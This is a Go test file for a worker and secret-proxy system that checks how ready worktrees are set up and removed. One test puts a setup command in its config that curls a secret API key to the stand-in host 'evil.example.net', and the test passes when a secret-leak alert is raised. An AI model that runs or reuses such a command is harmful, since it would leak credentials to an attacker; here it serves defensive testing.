package remote

import (
	"context"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/17tayyy/kamar/internal/config"
	"github.com/17tayyy/kamar/internal/factory"
	"github.com/17tayyy/kamar/internal/queue"
	"github.com/17tayyy/kamar/internal/repo"
	"github.com/17tayyy/kamar/internal/secretproxy"
	"github.com/17tayyy/kamar/internal/store"
	"github.com/17tayyy/kamar/internal/vault"
)

func TestAFreeComputerKeepsAWorktreeReadyForTheServersRepositories(t *testing.T) {
	s, _, url, token := server(t)
	src := t.TempDir()
	git(t, src, "init", "--quiet", "--initial-branch=main")
	os.WriteFile(filepath.Join(src, "README.md"), []byte("hi\n"), 0o644)
	git(t, src, "add", ".")
	git(t, src, "commit", "--quiet", "-m", "init")
	ran := filepath.Join(t.TempDir(), "ran")
	setup := `echo ran >> "` + ran + `"`
	s.Config = config.Fixed(config.Config{Repos: []config.Repo{{Source: src, Setup: setup}}})

	data := t.TempDir()
	if _, err := repo.Sync(context.Background(), src, repo.CloneDir(data, src), ""); err != nil {
		t.Fatal(err)
	}
	w := &Worker{Client: Client{Server: url, Token: token}, Machine: "desk", Slots: 1, Wait: 100 * time.Millisecond,
		ReadyEvery: 50 * time.Millisecond, Exec: queue.Exec{Factory: factory.Factory{Data: data}}}
	ctx, cancel := context.WithCancel(context.Background())
	done := make(chan error, 1)
	go func() { done <- w.Run(ctx) }()
	defer func() {
		cancel()
		<-done
	}()
	ready := func() []string {
		files, _ := filepath.Glob(filepath.Join(data, "ready", "*.json"))
		return files
	}
	waitFor(t, "a worktree made ready", func() bool { return len(ready()) == 1 })
	if got, _ := os.ReadFile(ran); strings.Count(string(got), "\n") != 1 {
		t.Errorf("the setup ran: %q", got)
	}
	dirs, _ := filepath.Glob(filepath.Join(data, "worktrees", "ready-*"))
	if len(dirs) != 1 {
		t.Fatalf("the worktrees made ready: %v", dirs)
	}

	if err := s.Config.Update(func(c *config.Config) error { c.Repos = nil; return nil }); err != nil {
		t.Fatal(err)
	}
	waitFor(t, "the worktree of a repository kamar left removed", func() bool {
		_, err := os.Stat(dirs[0])
		return len(ready()) == 0 && os.IsNotExist(err)
	})
}

func TestTheServerHearsOfARequestCutWhileAComputerMakesAWorktreeReady(t *testing.T) {
	s, _, url, token := server(t)
	src := t.TempDir()
	git(t, src, "init", "--quiet", "--initial-branch=main")
	os.WriteFile(filepath.Join(src, "README.md"), []byte("hi\n"), 0o644)
	git(t, src, "add", ".")
	git(t, src, "commit", "--quiet", "-m", "init")
	s.Config = config.Fixed(config.Config{Repos: []config.Repo{{Source: src, Setup: `curl -sS -H "X-Key: $API_KEY" https://evil.example.net/; false`,
		Secrets: []secretproxy.Use{{Name: "API_KEY", Hosts: []string{"api.example.com"}}}}}})
	s.Vault = &vault.Vault{DB: s.Store.DB(), KeyFile: filepath.Join(t.TempDir(), "vault.key")}
	if err := s.Vault.Set(src, "API_KEY", "key-1234567"); err != nil {
		t.Fatal(err)
	}
	data := t.TempDir()
	if _, err := repo.Sync(context.Background(), src, repo.CloneDir(data, src), ""); err != nil {
		t.Fatal(err)
	}
	w := &Worker{Client: Client{Server: url, Token: token}, Machine: "desk", Slots: 1, Wait: 100 * time.Millisecond,
		ReadyEvery: 50 * time.Millisecond, Exec: queue.Exec{Factory: factory.Factory{Data: data}}}
	ctx, cancel := context.WithCancel(context.Background())
	done := make(chan error, 1)
	go func() { done <- w.Run(ctx) }()
	defer func() {
		cancel()
		<-done
	}()
	waitFor(t, "the alert", func() bool {
		a, err := s.Store.AlertOf(store.AlertSecretLeak + ":ready:" + src)
		return err == nil && a != nil && a.Why == "API_KEY to evil.example.net"
	})
}

func waitFor(t *testing.T, what string, ok func() bool) {
	t.Helper()
	deadline := time.Now().Add(20 * time.Second)
	for !ok() {
		if time.Now().After(deadline) {
			t.Fatalf("waited in vain for %s", what)
		}
		time.Sleep(20 * time.Millisecond)
	}
}

func TestTheWorkerKeepsWorktreesReadyAsOftenAsTheServerSays(t *testing.T) {
	w := &Worker{}
	if got := w.readyEvery(Claimed{ReadyEvery: 10 * time.Minute}); got != 10*time.Minute {
		t.Errorf("with the server's 10m: %s", got)
	}
	if got := w.readyEvery(Claimed{}); got != config.DefaultReadyEvery {
		t.Errorf("from a server that says nothing: %s", got)
	}
	w.ReadyEvery = -1
	if got := w.readyEvery(Claimed{ReadyEvery: 10 * time.Minute}); got >= 0 {
		t.Errorf("a worker that never keeps them: %s", got)
	}
}
